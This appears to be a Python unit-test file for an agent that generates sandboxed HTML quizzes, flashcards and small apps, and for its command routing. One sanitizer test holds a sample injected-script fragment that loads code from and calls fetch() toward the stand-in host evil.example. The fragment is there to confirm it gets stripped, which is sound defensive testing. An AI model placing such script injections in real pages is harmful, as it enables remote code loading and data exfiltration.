"""Тесты генератора интерактивных HTML-приложений WebArtifactAgent (Этап 48)."""

from pathlib import Path
import tempfile
import unittest
from unittest.mock import MagicMock

from tools.agents import AgentContext, get_agent_registry, reset_agent_registry
from tools.agents.web_artifact import (
    STRICT_CSP_CONTENT,
    WebArtifactAgent,
    sanitize_html_fragment,
)
from tools.router import CommandRouter


class TestWebArtifactAgent(unittest.TestCase):
    def test_quiz_flashcards_and_csp_isolation(self):
        with tempfile.TemporaryDirectory() as tmp:
            agent = WebArtifactAgent(output_dir=tmp)

            res_quiz = agent.run(AgentContext(task="Викторина по Python"))
            self.assertTrue(res_quiz.success)
            self.assertEqual(res_quiz.data["kind"], "quiz")
            html_quiz = Path(res_quiz.created_files[0]).read_text(encoding="utf-8")
            self.assertIn(STRICT_CSP_CONTENT, html_quiz)
            self.assertIn("default-src 'none'", html_quiz)
            self.assertIn("connect-src 'none'", html_quiz)
            self.assertIn("QUESTIONS =", html_quiz)

            res_fc = agent.run(AgentContext(task="Флэш-карточки по английскому"))
            self.assertTrue(res_fc.success)
            self.assertEqual(res_fc.data["kind"], "flashcards")
            html_fc = Path(res_fc.created_files[0]).read_text(encoding="utf-8")
            self.assertIn("Resilience", html_fc)
            self.assertIn(STRICT_CSP_CONTENT, html_fc)

            res_app = agent.run(AgentContext(task="Сделай мини-приложение помодоро таймер"))
            self.assertTrue(res_app.success)
            self.assertEqual(res_app.data["kind"], "app")
            html_app = Path(res_app.created_files[0]).read_text(encoding="utf-8")
            self.assertIn("25:00", html_app)
            self.assertIn(STRICT_CSP_CONTENT, html_app)

    def test_sanitize_blocks_external_scripts_and_network_apis(self):
        dirty = (
            '<div>ok</div>'
            '<script src="https://evil.example/a.js"></script>'
            '<script>fetch("https://evil.example"); new XMLHttpRequest();</script>'
        )
        cleaned = sanitize_html_fragment(dirty)
        self.assertNotIn("https://evil.example/a.js", cleaned)
        self.assertNotIn("XMLHttpRequest", cleaned)
        self.assertNotIn("fetch(", cleaned)

    def test_router_registry_and_agent_integration(self):
        reset_agent_registry()
        reg = get_agent_registry()
        self.assertIsNotNone(reg.get("web_artifact"))

        router = CommandRouter()
        r1 = router.route("создай викторину по python")
        self.assertEqual(r1["type"], "web_artifact")
        self.assertEqual(r1["kind"], "quiz")

        r2 = router.route("сделай флэш-карточки по английскому")
        self.assertEqual(r2["type"], "web_artifact")
        self.assertEqual(r2["kind"], "flashcards")

        r3 = router.route("создай интерактивный калькулятор")
        self.assertEqual(r3["type"], "web_artifact")
        self.assertEqual(r3["kind"], "app")

        # Юнит-тесты не перехватываются как викторина
        r_ut = router.match_web_artifact("напиши юнит-тест для модуля auth")
        self.assertIsNone(r_ut)

        from tools.agent import Agent
        with tempfile.TemporaryDirectory() as tmp:
            wa = WebArtifactAgent(output_dir=tmp)
            reg.register(wa, override=True)
            mock_ctx = MagicMock()
            mock_ctx.memory_manager = MagicMock()
            mock_ctx.memory_manager.get_summary_text.return_value = ""
            ag = Agent(
                context_manager=mock_ctx,
                ai_client=MagicMock(),
                bridge=None,
                image_context_path=Path(tmp) / "img.json",
            )
            out = ag.process("создай викторину по математике")
            self.assertEqual(out.get("type"), "web_artifact")
            self.assertTrue(out.get("success"))
            self.assertEqual(len(out.get("created_files") or []), 1)
            self.assertTrue(Path(out["created_files"][0]).is_file())
        reset_agent_registry()


if __name__ == "__main__":
    unittest.main()
